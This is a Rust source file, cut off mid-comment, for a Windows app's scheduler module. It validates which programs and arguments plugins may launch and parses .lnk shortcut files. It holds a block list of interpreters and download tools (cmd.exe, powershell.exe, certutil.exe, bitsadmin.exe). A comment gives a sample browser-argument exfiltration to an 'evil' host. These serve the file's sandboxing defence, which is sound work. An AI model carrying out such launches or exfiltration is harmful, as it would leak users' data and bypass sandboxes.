//! 定时任务模块。
//!
//! 镜像 Python 版 `scheduler.py`：
//! - 三种调度：daily（每日 HH:MM）/ once（一次性）/ interval（窗口内每 N 分钟）
//! - 后台检查线程（30 秒轮询），到点执行目标程序
//! - 启用/禁用/删除/编辑
//! - 持久化到 `data/focusflow_scheduler.db`

use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use chrono::{Local, NaiveDateTime, Timelike};

use crate::paths;

/// 定时任务。
#[derive(Debug, Clone)]
pub struct ScheduledTask {
    pub id: i64,
    pub name: String,
    pub target_path: String,
    pub args: String,
    pub schedule_type: String,
    pub schedule_time: String,
    pub enabled: bool,
    pub last_run: Option<String>,
    /// 上一次启动没成功的直接原因（成功启动或修好后被清掉）。
    ///
    /// 目标被卸载、白名单拒绝、调度时刻解不开、连续三次起不来 —— 这些原先只写进
    /// 默认可能关着的日志，面板上那条任务照旧显示"启用 / 上次执行：从未"。
    pub last_error: Option<String>,
    pub created_at: String,
}

pub fn db_path() -> std::path::PathBuf {
    paths::data_dir().join("focusflow_scheduler.db")
}

/// 打开日程库：同一线程内复用（方案 3.9.1 的 A 档，理由同 `accounting::open`）。
fn open() -> rusqlite::Result<crate::db::connection::AuxConn> {
    crate::db::connection::aux_conn(&db_path(), |conn| {
        conn.pragma_update(None, "journal_mode", "WAL").ok();
        conn.pragma_update(None, "synchronous", "NORMAL").ok();
        conn.busy_timeout(std::time::Duration::from_secs(15)).ok();
    })
}

/// 老库补 `last_error` 列（幂等）。
///
/// Python 时代整份复制进来的库、或升级前的本仓库都没有这一列。`init_db` 会补；
/// 读侧也再确认一次 —— 有的用例/升级路径直接换掉整张表，不能假设建表语句刚跑过。
fn ensure_last_error_column(conn: &rusqlite::Connection) -> rusqlite::Result<()> {
    let mut stmt = conn.prepare("PRAGMA table_info(scheduled_tasks)")?;
    let mut rows = stmt.query([])?;
    while let Some(row) = rows.next()? {
        let name: String = row.get(1)?;
        if name.eq_ignore_ascii_case("last_error") {
            return Ok(());
        }
    }
    conn.execute_batch("ALTER TABLE scheduled_tasks ADD COLUMN last_error TEXT")?;
    Ok(())
}

/// 初始化表结构（幂等）。
pub fn init_db() -> anyhow::Result<()> {
    let conn = open()?;
    conn.execute_batch(
        "CREATE TABLE IF NOT EXISTS scheduled_tasks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT NOT NULL,
            target_path TEXT NOT NULL,
            args TEXT,
            schedule_type TEXT NOT NULL DEFAULT 'daily',
            schedule_time TEXT NOT NULL,
            enabled INTEGER NOT NULL DEFAULT 1,
            last_run TEXT,
            created_at TEXT NOT NULL,
            last_error TEXT
        );",
    )?;
    ensure_last_error_column(&conn)
        .map_err(|e| anyhow::anyhow!("补齐定时任务的 last_error 列失败: {e}"))?;
    // 把遗留的 NULL `args` 补成空串。schema 里这列可空（Python 版就这么存），而读侧
    // 要把它当非 Option 的 String 用；库里留着 NULL 的话，那条任务会在所有"要读 args"
    // 的面上凭空消失（见 get_all_tasks 的逐行解码）。补一次比在每个读点各自兜底强。
    let n = conn
        .execute("UPDATE scheduled_tasks SET args='' WHERE args IS NULL", [])
        .map_err(|e| anyhow::anyhow!("补齐 args 为 NULL 的定时任务失败: {e}"))?;
    if n > 0 {
        tracing::warn!("定时任务库里有 {n} 条 args 为 NULL 的记录（旧版本遗留），已补成空串");
    }
    // 同一手的第二件：把三个文本列的首尾空白清掉。写侧现在存的就是 trim 过的值，
    // 但库里可能躺着旧写法留下的 `"2026-12-01 10:00 "` 或 `" C:\\Windows\\notepad.exe"`。
    // 前者 `should_run` 拿原串去 parse ⇒ 永远解析失败、永远不执行、一行日志都不留；
    // 后者更狠：`execute_task` 会拿库里那条原始串再过一次"必须绝对路径"的校验，
    // 判成**永久**拒绝（不是"此刻读不到"那一类），这条任务从此再也不试第二次。
    // 旧版 Python 的调度库是整份复制进来的（`migration.rs` 的 AUX_DBS），那批行
    // 靠写侧修不到，只能在这里规范化一次。
    //
    // 用 Rust 的 `str::trim` 而不是 SQL 的 `TRIM()`：SQL 那个只去空格，而写侧那把尺子
    // 去掉的是所有首尾空白 —— 拿 SQL 版就会留下"带 tab 的历史行修不到"的半个口径。
    let rows: Vec<(i64, String, String, String)> = {
        let mut stmt = conn
            .prepare("SELECT id, target_path, args, schedule_time FROM scheduled_tasks")
            .map_err(|e| anyhow::anyhow!("读取待规范化的定时任务失败: {e}"))?;
        let mapped = stmt
            .query_map([], |r| {
                Ok((
                    r.get::<_, i64>(0)?,
                    r.get::<_, String>(1)?,
                    r.get::<_, String>(2)?,
                    r.get::<_, String>(3)?,
                ))
            })
            .map_err(|e| anyhow::anyhow!("读取待规范化的定时任务失败: {e}"))?;
        // 整行读不出来的那几条不许被 `flatten()` 静默跳过：它们正是"历史脏行"里
        // 最坏的一档（旧库的列可空、结构对不上），跳过就等于永远治不好，而执行期
        // 那边仍在按原串判，最后只看到"这条任务再也不执行"。
        let mut kept = Vec::new();
        let mut dropped = 0usize;
        let mut first_err: Option<String> = None;
        for row in mapped {
            match row {
                Ok(v) => kept.push(v),
                Err(e) => {
                    dropped += 1;
                    if first_err.is_none() {
                        first_err = Some(e.to_string());
                    }
                }
            }
        }
        if dropped > 0 {
            tracing::error!(
                "定时任务空白规范化：有 {dropped} 行读不出来（第一个原因：{}）—— \
                 这些任务这一轮没被规范化，行为仍是原样",
                first_err.unwrap_or_else(|| "(没带上原因)".to_string())
            );
        }
        kept
    };
    let mut healed = 0usize;
    for (id, target, args, time) in rows {
        let (t2, a2, s2) = (
            target.trim().to_string(),
            args.trim().to_string(),
            time.trim().to_string(),
        );
        if t2 == target && a2 == args && s2 == time {
            continue;
        }
        // 只动这三列：`last_run` 是防同日重跑的锚，规范化空白不算"改了调度时刻"
        conn.execute(
            "UPDATE scheduled_tasks SET target_path=?1, args=?2, schedule_time=?3 WHERE id=?4",
            rusqlite::params![t2, a2, s2, id],
        )
        .map_err(|e| anyhow::anyhow!("规范化定时任务的空白失败: {e}"))?;
        healed += 1;
    }
    if healed > 0 {
        tracing::warn!(
            "定时任务库里有 {healed} 条目标/参数/时刻带首尾空白（旧版本遗留），已规范化"
        );
    }
    Ok(())
}

/// 允许作为定时任务目标的扩展名。
///
/// 只有 `.exe`。另外三类都各自对应一个确定缺陷，不是「暂未支持」：
/// - `.bat` / `.cmd`：`CreateProcess` 不直接执行批处理，而是交给 `cmd.exe` 解释，
///   且参数会被 cmd 二次解析（Rust 安全公告 RUSTSEC-2024-0037）。等于把黑名单里
///   刻意封掉的 `cmd.exe` 用扩展名请回来，而脚本内容不受任何白名单约束。
/// - `.lnk`：不是"暂未支持"，而是**不能直接启动** —— shell item 只有
///   `ShellExecute` 会解析，而 `ShellExecute` 会连链接自带的参数一起放行任意
///   程序（可以是 `cmd.exe`），整个白名单作废。现在走 [`launch_target_of`]：
///   先把链接指向的本体解析出来，按 `.exe` 那一套完整校验之后启动本体，
///   参数只用任务自己存的那份。
const EXECUTABLE_EXTENSIONS: [&str; 1] = ["exe"];

/// 明确禁止作为定时任务目标的可执行文件名（小写）。
///
/// 定时任务是「持久化的进程启动通道」，而插件 API 也暴露了它：任意 `.lua`
/// 若能用 `cmd.exe /c ...`、`powershell.exe -EncodedCommand ...` 之类启动解释器，
/// 就等于完整绕过插件沙箱（沙箱只剔除了 io/os 高危函数）。这里在入口与
/// 执行前双重拦截。
const BLOCKED_EXECUTABLES: [&str; 16] = [
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "installutil.exe",
    "msbuild.exe",
    "forfiles.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "conhost.exe",
    "explorer.exe",
    "wsl.exe",
];

/// 允许作为定时任务目标的可执行文件名（小写）。
///
/// 默认只放行常见「用户应用」：即便插件作者是恶意的，也无法借此启动解释器
/// 或系统二进制。用户可在 `config.ini` 的 `[scheduler] allow_extra` 里追加
/// 自己的白名单（逗号分隔的文件名），扩展时仍受 [`BLOCKED_EXECUTABLES`] 约束。
///
/// 这套控制挡住的是「文件名伪装」（改名、`..\`、8.3 短名、符号链接、非受信
/// 目录），挡不住**内容伪装**：能在 `C:\Windows\System32` 里创建一个硬链接并
/// 命名为 `calc.exe` 的前提是已经有管理员写权限，那时也不必绕这个白名单。
/// 也就是说这里的信任边界是「系统目录里的文件由 Windows 保护」，不是文件哈希。
const ALLOWED_EXECUTABLES: [&str; 24] = [
    "notepad.exe",
    "write.exe",
    "wordpad.exe",
    "mspaint.exe",
    "calc.exe",
    "charmap.exe",
    "snippingtool.exe",
    "magnify.exe",
    "osk.exe",
    "code.exe",
    "devenv.exe",
    "idea64.exe",
    "chrome.exe",
    "msedge.exe",
    "firefox.exe",
    "iexplore.exe",
    "opera.exe",
    "brave.exe",
    "vlc.exe",
    "wmplayer.exe",
    "spotify.exe",
    "winword.exe",
    "excel.exe",
    "powerpnt.exe",
];

/// 内置白名单程序允许存放的目录（已 canonicalize，供组件前缀比较）。
///
/// 只比对文件名等于允许把任意程序改名成 `notepad.exe` 丢进临时目录，
/// 因此内置白名单必须同时限制来源目录。
fn trusted_exe_dirs() -> Vec<std::path::PathBuf> {
    const KEYS: [&str; 5] = [
        "WINDIR",
        "SystemRoot",
        "ProgramFiles",
        "ProgramFiles(x86)",
        "ProgramW6432",
    ];
    let mut dirs = Vec::new();
    for key in KEYS {
        if let Some(p) = std::env::var_os(key) {
            // 空串不是"根目录"：`PathBuf::from("").canonicalize()` 会失败，
            // 留下来的空路径会让 `is_under` 匹配一切（见那条函数的空根判据）。
            if p.is_empty() {
                continue;
            }
            let p = std::path::PathBuf::from(p);
            dirs.push(p.canonicalize().unwrap_or(p));
        }
    }
    dirs
}

/// Windows 路径大小写不敏感：按路径组件逐一比较，忽略 ASCII 大小写。
fn is_under(root: &std::path::Path, dir: &std::path::Path) -> bool {
    // 空根**不是**"什么都在它下面"：`ProgramFiles` 被设成空串时，那条"只认系统
    // 安装目录"的闸会放行任意路径（改名的 whitelist 程序丢进 %TEMP% 也能过）。
    if root.components().next().is_none() {
        return false;
    }
    let mut r = root.components();
    let mut d = dir.components();
    loop {
        match (r.next(), d.next()) {
            (None, _) => return true,
            (Some(_), None) => return false,
            (Some(a), Some(b)) => {
                let same = match (a.as_os_str().to_str(), b.as_os_str().to_str()) {
                    (Some(x), Some(y)) => x.eq_ignore_ascii_case(y),
                    _ => a == b,
                };
                if !same {
                    return false;
                }
            }
        }
    }
}

/// 两条"去登记 allow_extra"的拒绝提示共用的后半句（一句话只许有一份）。
const ALLOW_EXTRA_HINT: &str = "（config.ini 只在程序启动时读一次，登记后要重启程序才生效）";

/// `config.ini` `[scheduler] allow_extra` 追加的白名单（逗号分隔文件名）。
///
/// **这个函数读到的是内存里那份配置，不是盘上的文件**：`config::instance()` 是 `OnceLock`，
/// 只在启动时 `load()` 一次，运行期没有任何重读入口（设置页的 `set()` 也只写内存 + 去抖落盘）。
/// 所以下面两条拒绝提示都必须带上 [`ALLOW_EXTRA_HINT`] —— 它们让用户去手改 `config.ini`，
/// 而手改之后不重启就等于什么都没发生：用户照着提示改完、保存、回来继续看同一条拒绝，
/// 只会怀疑自己写错了文件名。逐行重写那条路会保住他写的这一行（未知键不删），
/// 所以丢的不是编辑，是他的时间与信任。
fn extra_allowed_executables() -> Vec<String> {
    crate::config::instance()
        .get_or("scheduler", "allow_extra", "")
        .split(',')
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty())
        .collect()
}

/// 参数总长度上限：超出即拒绝，避免把整份追踪数据塞进一个参数。
const MAX_ARGS_LEN: usize = 260;

/// 按 shell 风格切分参数：空白分词，但双引号内的空白算作同一个参数。
///
/// 只用 `split_whitespace` 会把 `C:\My Notes\日报.txt` 拆成两个参数（第二个
/// 还带着引号），而引号又被参数白名单禁止 —— 等于「带空格的路径根本表达不出来，
/// 硬写就被静默拆错」。切分后再逐个校验去引号的值，安全性质不变。
fn split_args(raw: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_quote = false;
    let mut started = false;
    for c in raw.chars() {
        match c {
            '"' => {
                in_quote = !in_quote;
                started = true;
            }
            c if c.is_whitespace() && !in_quote => {
                if started {
                    out.push(std::mem::take(&mut cur));
                    started = false;
                }
            }
            c => {
                cur.push(c);
                started = true;
            }
        }
    }
    if started {
        out.push(cur);
    }
    out
}

/// 校验任务参数。
///
/// 定时任务是插件唯一的「带网络出口」通道：Lua 沙箱拿掉 io/os 后没有 socket，
/// 但白名单里有 `chrome.exe`/`msedge.exe`/`firefox.exe`，于是
/// `scheduler_add(..., "--app=https://evil/?d=<追踪数据>")` 就是一次静默外带。
/// 本函数的口径是「只启动程序，不指挥程序」：
/// - 拒绝开关（`-` 或 `/` 开头）：`--load-extension`、`--user-data-dir` 本身就是
///   任意代码执行入口，比 URL 外带更严重；
/// - 拒绝 URL 形态（含 `/`、`?`、`#`、`@`、`:` 非盘符）：外带的载体；
/// - 拒绝 UNC（`\\server\share`）：会让白名单程序向对端发起 NTLM 认证，等于凭据外带；
/// - 拒绝裸主机名（带 `.` 却不带 `\`，如 `www.attacker.tld`）：浏览器会把它当搜索词
///   送进默认搜索引擎，同样泄漏内容；
/// - 禁 shell 元字符与 `%VAR%` 展开、禁控制字符；
/// - 非 ASCII 只允许出现在「盘符绝对路径」里（`C:\笔记\日报.txt`）。这样中文路径可用，
///   又不必担心全角 `：／` 之类同形字绕过 scheme 判断——那条 token 不再是纯 ASCII，
///   也没有盘符前缀，直接被同一规则拦掉。
///
/// 双引号只作**分组**用途（`"C:\My Notes\日报.txt"` 算一个参数）：引号在逐条校验前
/// 就被 split_args 剥掉，里面的值仍要过同一套规则，所以它不构成绕行口子。
fn validate_task_args(args: &str) -> anyhow::Result<()> {
    let t = args.trim();
    if t.is_empty() {
        return Ok(());
    }
    if t.chars().count() > MAX_ARGS_LEN {
        anyhow::bail!("任务参数过长（上限 {MAX_ARGS_LEN} 字符）");
    }
    if t.chars().any(|c| c.is_control()) {
        anyhow::bail!("任务参数不能包含控制字符");
    }
    for tok in split_args(t) {
        if tok.starts_with('-') || tok.starts_with('/') {
            anyhow::bail!("任务参数不支持命令行开关（发现 {tok}）");
        }
        if tok.starts_with(r"\\") {
            anyhow::bail!("任务参数不支持 UNC 路径（会触发对外主机的 NTLM 认证）");
        }
        if tok.contains([
            '/', '&', '|', ';', '<', '>', '^', '%', '\'', '?', '#', '@', '*',
        ]) {
            anyhow::bail!("任务参数包含被禁止的字符或 URL 形态（{tok}）");
        }
        // 唯一允许的 `:` 是盘符分隔符：`C:\...`
        if let Some(i) = tok.find(':') {
            let b = tok.as_bytes();
            let is_drive = i == 1 && b[0].is_ascii_alphabetic() && b.get(i + 1) == Some(&b'\\');
            if !is_drive {
                anyhow::bail!("任务参数只能是本地绝对路径或简单名称（发现 {tok}）");
            }
        }
        let drive_path = tok.len() > 3
            && tok.as_bytes()[0].is_ascii_alphabetic()
            && tok.as_bytes()[1] == b':'
            && tok.as_bytes()[2] == b'\\';
        if !drive_path {
            if !tok.chars().all(|c| c.is_ascii_graphic()) {
                anyhow::bail!("非盘符绝对路径的参数只能是可打印 ASCII（发现 {tok}）");
            }
            if tok.contains('.') && !tok.contains('\\') {
                anyhow::bail!("任务参数需是带反斜杠的绝对路径，不接受裸主机名（{tok}）");
            }
        }
    }
    Ok(())
}

/// 校验任务目标路径：绝对路径、可 canonicalize（即真实存在且解析掉符号链接），
/// 扩展名为 `.exe`，文件名在白名单内且不在黑名单内；
/// 内置白名单还要求文件确实位于系统安装目录之一。
///
/// 定时任务是持久化的进程启动通道，入口（插件 API / 未来 UI）统一在此拦截；
/// [`execute_task`] 执行前还会再校验一次，防止库文件被外部改写后绕过入口。
fn validate_task_target(target_path: &str) -> anyhow::Result<()> {
    let t = target_path.trim();
    if t.is_empty() {
        anyhow::bail!("目标程序路径不能为空");
    }
    validate_exe_target(&launch_target_of(t)?)
}

/// 快捷方式扩展名（大小写不敏感）。
const LINK_EXTENSIONS: [&str; 1] = ["lnk"];

/// 读取 `.lnk` 的体积上限：真实快捷方式只有几 KB，超大文件一律拒绝，
/// 免得有人塞一个巨型文件让调度线程去 read 进内存。
const LNK_MAX_BYTES: u64 = 64 * 1024;

fn is_link_file(p: &std::path::Path) -> bool {
    p.extension()
        .and_then(|e| e.to_str())
        .map(|e| LINK_EXTENSIONS.contains(&e.to_ascii_lowercase().as_str()))
        .unwrap_or(false)
}

/// 把「任务里存的目标路径」换算成真正要 `CreateProcess` 的程序路径。
///
/// `.exe` 原样返回；`.lnk` 解析出链接指向的本体（只跟一级，不做链式跳转）。
/// 校验与执行共用这一个口径 —— 否则入口按解析后的目标放行、执行时却拿原始
/// `.lnk` 去启动（`CreateProcess` 不认 shell item），两边说的不是同一个东西。
fn launch_target_of(target: &str) -> anyhow::Result<std::path::PathBuf> {
    let p = std::path::Path::new(target);
    if !is_link_file(p) {
        return Ok(p.to_path_buf());
    }
    let size = match std::fs::metadata(p) {
        // stat 读不到原先被折成"体积异常"这个**永久**判定（`unwrap_or(u64::MAX)`），
        // 于是盘 momentarily 不可用就等同于"这个快捷方式永远不合格"。
        Ok(m) => m.len(),
        Err(e) => {
            return Err(anyhow::Error::new(TargetCurrentlyUnavailable {
                shown: target.to_string(),
                reason: format!("快捷方式 stat 失败: {e}"),
            }))
        }
    };
    if size > LNK_MAX_BYTES {
        anyhow::bail!("快捷方式体积异常（{size} 字节），已拒绝读取: {target}");
    }
    let bytes = std::fs::read(p).map_err(|e| {
        anyhow::Error::new(TargetCurrentlyUnavailable {
            shown: target.to_string(),
            reason: format!("快捷方式不可读: {e}"),
        })
    })?;
    let resolved = parse_lnk_target(&bytes).ok_or_else(|| {
        anyhow::anyhow!(
            "无法从快捷方式中解析出本地目标程序（网络位置、控制面板项等一律不支持）: {target}"
        )
    })?;
    let rp = std::path::PathBuf::from(&resolved);
    if is_link_file(&rp) {
        anyhow::bail!("快捷方式指向另一个快捷方式，只支持一级链接: {target} -> {resolved}");
    }
    tracing::debug!("快捷方式 {target} 解析为目标 {resolved}");
    Ok(rp)
}

/// MS-SHLLINK 固定头长度（HeaderSize 必须是这个值）。
const LNK_HEADER_SIZE: usize = 76;

/// 从 Windows 快捷方式（MS-SHLLINK）里解析出目标程序路径。
///
/// 只取链接指向的**本体路径**，刻意忽略链接自带的 WorkingDir / Arguments /
/// IconLocation：否则一个 `.lnk` 就能往白名单程序的命令行里塞任意参数，而那正是
/// 这套白名单要挡住的事。也不解析 `LinkTargetIDList` 里的 PIDL（相对 CSIDL 的
/// 还原面太大、伪装空间也多），因此只认 `LinkInfo.LocalBasePath`。
///
/// 全程用带边界的取值：release 配置是 `panic = "abort"`，一次越界就是整个应用消失。
pub(crate) fn parse_lnk_target(bytes: &[u8]) -> Option<String> {
    // Shell Link 的 CLSID {00021401-0000-0000-C000-000000000046}，按小端原样存于头里。
    // 前三字节必须是 01 14 02 —— 早期 fixture 里写成 01 14 00 时，自造的用例全过、
    // 真实快捷方式全挂（校验和被测试与实现同时写错时，测试就一点用也没有）。
    const CLSID: [u8; 16] = [
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x46,
    ];
    let head = bytes.get(..LNK_HEADER_SIZE)?;
    if u32::from_le_bytes(head[0..4].try_into().ok()?) != LNK_HEADER_SIZE as u32 {
        return None;
    }
    if head[4..20] != CLSID {
        return None;
    }
    let flags = u32::from_le_bytes(head[20..24].try_into().ok()?);
    // MS-SHLLINK 2.1.1 的 LinkFlags。位序必须照抄：`0x02` 才是"带 LinkInfo"。
    // 本机开始菜单里 25 个真实快捷方式的 flags 都是 0x40DF，早先按 0x20/0x40
    // 判断时它们被整批判成不可解析（那两位其实是参数段与图标段）。
    const HAS_IDLIST: u32 = 0x0000_0001;
    const HAS_LINK_INFO: u32 = 0x0000_0002;
    const NO_LINK_INFO: u32 = 0x0000_0100;
    let mut off = LNK_HEADER_SIZE;
    if flags & HAS_IDLIST != 0 {
        let idlist_len = u16::from_le_bytes(bytes.get(off..off + 2)?.try_into().ok()?) as usize;
        off = off.checked_add(2)?.checked_add(idlist_len)?;
    }
    // 没有 LinkInfo 就只有 PIDL，而我们不解析 PIDL（相对 CSIDL 的还原面太大、
    // 能伪装的地方也多）
    if flags & HAS_LINK_INFO == 0 || flags & NO_LINK_INFO != 0 {
        return None;
    }
    const VOLUME_ID_AND_LOCAL_BASE_PATH: u32 = 0x0000_0001;
    let li = off;
    let li_size = u32::from_le_bytes(bytes.get(li..li + 4)?.try_into().ok()?) as usize;
    let li_flags = u32::from_le_bytes(bytes.get(li + 8..li + 12)?.try_into().ok()?);
    if li_flags & VOLUME_ID_AND_LOCAL_BASE_PATH == 0 {
        return None;
    }
    local_base_path_in_link_info(bytes, li, li_size)
}

/// LinkInfo 头部里"偏移字段"所在的字节区间（前 12 字节是 size / headerSize / flags）。
const LINK_INFO_FIELD_RANGE: std::ops::Range<usize> = 12..28;

/// 在 LinkInfo 里定位 LocalBasePath。
///
/// **刻意不假定字段顺序**：把头部每个 u32 都当成候选偏移，只接受指向
/// 「盘符 + 分隔符」形态字符串的那个。理由很实际 —— 本机开始菜单的真实快捷方式按
/// "第 4 个字段就是 LocalBasePathOffset" 来读，读到的全是 VolumeID 块（size + 类型
/// 3 + FILETIME + 卷标），真正的路径在下一个字段指向的位置；各家生成器的排布并不
/// 完全一致，而猜错的后果是拿一段二进制去启动。判定条件够硬（必须以 `X:\` 或
/// UTF-16 形态的 `X:\` 开头），指错的空间几乎没有。
fn local_base_path_in_link_info(bytes: &[u8], li: usize, li_size: usize) -> Option<String> {
    let end = li.checked_add(li_size)?.min(bytes.len());
    let limit = li.checked_add(LINK_INFO_FIELD_RANGE.end)?.min(end);
    let mut o = li.checked_add(LINK_INFO_FIELD_RANGE.start)?;
    while o + 4 <= limit {
        let candidate = u32::from_le_bytes(bytes[o..o + 4].try_into().ok()?) as usize;
        if candidate > 0 {
            if let Some(p) = read_path_at(bytes, li.checked_add(candidate)?) {
                return Some(p);
            }
        }
        o += 4;
    }
    None
}

/// 从 `at` 处读一条路径字符串，ANSI 与 UTF-16LE 两种形态都认。
///
/// 形态不符（不是「盘符 + 分隔符」开头、含控制字符、超长、找不到结束符）一律 None：
/// 宁可让调用方给出"解析不出目标"的明确拒绝，也不猜一个路径出来开进程。
fn read_path_at(bytes: &[u8], at: usize) -> Option<String> {
    let head3 = bytes.get(at..at + 3)?;
    if head3[0].is_ascii_alphabetic() && head3[1] == b':' && matches!(head3[2], b'\\' | b'/') {
        let mut out: Vec<u8> = Vec::new();
        let mut terminated = false;
        let mut i = at;
        while let Some(&b) = bytes.get(i) {
            if b == 0 {
                terminated = true;
                break;
            }
            if !b.is_ascii_graphic() && b != b' ' {
                return None;
            }
            out.push(b);
            if out.len() > 4096 {
                return None;
            }
            i += 1;
        }
        // 没有结束符就是被截断过：这时候拿到的是半个路径，绝不能拿去启动
        if !terminated || out.is_empty() {
            return None;
        }
        return String::from_utf8(out).ok();
    }
    let head6 = bytes.get(at..at + 6)?;
    if head6[0].is_ascii_alphabetic()
        && head6[1] == 0
        && head6[2] == b':'
        && head6[3] == 0
        && matches!(head6[4], b'\\' | b'/')
        && head6[5] == 0
    {
        let mut vals: Vec<u16> = Vec::new();
        let mut i = at;
        loop {
            let u = u16::from_le_bytes(bytes.get(i..i + 2)?.try_into().ok()?);
            if u == 0 {
                break;
            }
            if u < 0x20 {
                return None;
            }
            vals.push(u);
            if vals.len() > 4096 {
                return None;
            }
            i += 2;
        }
        let s = String::from_utf16(&vals).ok()?;
        if !s.is_empty() {
            return Some(s);
        }
    }
    None
}

/// 对一个**已经确定要启动的程序路径**做全部白名单校验（绝对路径、可 canonicalize、
/// `.exe`、文件名黑白名单、内置白名单还要求来源目录可信）。
fn validate_exe_target(p: &std::path::Path) -> anyhow::Result<()> {
    let shown = p.display();
    if !p.is_absolute() {
        anyhow::bail!("目标程序必须是绝对路径: {shown}");
    }
    let ext_ok = p
        .extension()
        .and_then(|e| e.to_str())
        .map(|e| EXECUTABLE_EXTENSIONS.contains(&e.to_ascii_lowercase().as_str()))
        .unwrap_or(false);
    if !ext_ok {
        anyhow::bail!(
            "目标程序仅支持 {}（快捷方式会先解析成它指向的 .exe）",
            EXECUTABLE_EXTENSIONS
                .iter()
                .map(|e| format!(".{e}"))
                .collect::<Vec<_>>()
                .join(" / ")
        );
    }
    // 必须 canonicalize：它把 `..\`、8.3 短名、符号链接/junction 全部还原成真实
    // 路径，后续的文件名与来源目录判断才有意义（否则 `notepad.exe` 可以是任何文件）。
    let canon = match p.canonicalize() {
        Ok(c) => c,
        Err(e) => {
            // 打不开/查不到 = 此刻的状态，不是"这个目标不该跑"（见类型注释）
            return Err(anyhow::Error::new(TargetCurrentlyUnavailable {
                shown: shown.to_string(),
                reason: e.to_string(),
            }));
        }
    };
    let file_name = canon
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or_default()
        .to_ascii_lowercase();
    if !file_name.ends_with(".exe") {
        anyhow::bail!("canonicalize 后目标不是 .exe: {file_name}");
    }
    if BLOCKED_EXECUTABLES.contains(&file_name.as_str()) {
        anyhow::bail!("{file_name} 属于被禁止的解释器/系统程序，不能作为定时任务目标");
    }
    let extra = extra_allowed_executables();
    let from_extra = extra.contains(&file_name);
    if !ALLOWED_EXECUTABLES.contains(&file_name.as_str()) && !from_extra {
        anyhow::bail!(
            "{file_name} 不在定时任务白名单内；如需放行请在 config.ini 的 \
             [scheduler] allow_extra 中添加该文件名{ALLOW_EXTRA_HINT}"
        );
    }
    // 内置白名单只保证「这个文件名可信」，来源目录必须同时可信；
    // 用户在 allow_extra 里写的文件名是他自己的显式授权，不再限制目录。
    if !from_extra {
        let parent = canon.parent().unwrap_or(&canon);
        let trusted = trusted_exe_dirs();
        if !trusted.iter().any(|root| is_under(root, parent)) {
            anyhow::bail!(
                "{file_name} 不在系统安装目录内（实际位置 {}），可能是改名后的其他程序；\
                 确实需要请在 config.ini 的 [scheduler] allow_extra 中登记该文件名{ALLOW_EXTRA_HINT}",
                parent.display()
            );
        }
    }
    Ok(())
}

/// 执行前的唯一决定：解析目标 → 校验解析结果 → 校验参数，返回真正要启动的路径。
///
/// 刻意只解析一次。早先的写法是 `validate_task_target(原始路径)`（内部解析一遍 `.lnk`）
/// 之后再 `launch_target_of(原始路径)`（又解析一遍）：两次之间链接文件被改写时，校验
/// 通过的就已经不是真正要启动的那个程序 —— 双次解析等于没校验。
fn approved_launch_target(target: &str, args: &str) -> anyhow::Result<std::path::PathBuf> {
    let exe = launch_target_of(target)?;
    validate_exe_target(&exe)?;
    validate_task_args(args)?;
    Ok(exe)
}

/// 「这一刻读不到它」，而**不是**「这个目标不该被启动」。
///
/// 休眠的 USB 盘、杀软首扫、开机还没就绪的网络盘都会让 `canonicalize`/`metadata`/`read`
/// 临时失败。调用方必须把它和真正的白名单拒绝分开 —— 后者重试多少次都不会变好，
/// 前者下一轮多半就好了。本文件 `LAUNCH_FAILURE_BACKOFF_AFTER` 那段注释早就把这类
/// 失败写成「瞬时」，只是执行路径从来没照这个分过（一律折成 `Refused`）。
///
/// 用类型而不是文本匹配来分派：`e.downcast_ref::<Self>()`。
#[derive(Debug)]
struct TargetCurrentlyUnavailable {
    shown: String,
    reason: String,
}

impl std::fmt::Display for TargetCurrentlyUnavailable {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "目标程序不可用: {}（{}）", self.shown, self.reason)
    }
}

impl std::error::Error for TargetCurrentlyUnavailable {}

/// 供 UI / 插件预检：目标程序与参数会不会被接受，返回可读原因。
///
/// 这是**预检**（不落库），给界面在用户点下之前把话说明白用。真正的判定以
/// [`add_task`] 的返回原因为准 —— 它才一次做完「目标 + 参数 + 调度」，而且不存在
/// 预检与入库之间文件被改掉的窗口。
pub fn check_target(target_path: &str, args: &str) -> Result<(), String> {
    validate_task_target(target_path)
        .and_then(|_| validate_task_args(args))
        .map_err(|e| e.to_string())
}

/// 入库前的完整校验：目标、参数、调度。
///
/// 调度这一项早前**完全没有入口校验**（只有 UI 侧的 `validate_schedule`，而定时任务
/// 唯一的入口是插件 API），于是 `"abc:xyz"` 这类值能入库；`should_run` 又把它按
/// 00:00 解释，任务一建出来就在当轮 30 秒轮询里立刻启动了目标程序。
fn validate_task_entry(
    target_path: &str,
    args: &str,
    schedule_type: &str,
    schedule_time: &str,
) -> anyhow::Result<()> {
    validate_task_target(target_path)?;
    validate_task_args(args)?;
    let (ok, msg) = validate_schedule(schedule_type, schedule_time);
    if !ok {
        anyhow::bail!("调度配置无效（{msg}）");
    }
    Ok(())
}

/// 添加定时任务，返回新记录 id；失败时给出可直接显示的原因。
pub fn add_task(
    name: &str,
    target_path: &str,
    args: &str,
    schedule_type: &str,
    schedule_time: &str,
    enabled: bool,
) -> anyhow::Result<i64> {
    if let Err(e) = validate_task_entry(target_path, args, schedule_type, schedule_time) {
        tracing::warn!("添加定时任务被拒绝（{name}）: {e}");
        return Err(e);
    }
    let created = Local::now().format("%Y-%m-%d %H:%M:%S").to_string();
    // 入库的必须是**校验过的那个串**：校验判的是 trim 之后的值，而这里原先直接把原样
    // 字符串写下去。`"2026-12-01 10:00 "`（面板里从记事本粘出来很容易带上尾随空格）
    // 于是变成"校验通过、入库、然后 `should_run` 永远解析失败返回 false"——一条看着
    // 已排好、实际永不执行、也一行日志都没有的任务。
    // 目标路径与参数是同一族的另一半，而且后果更狠：`execute_task` 会拿库里那条原始串
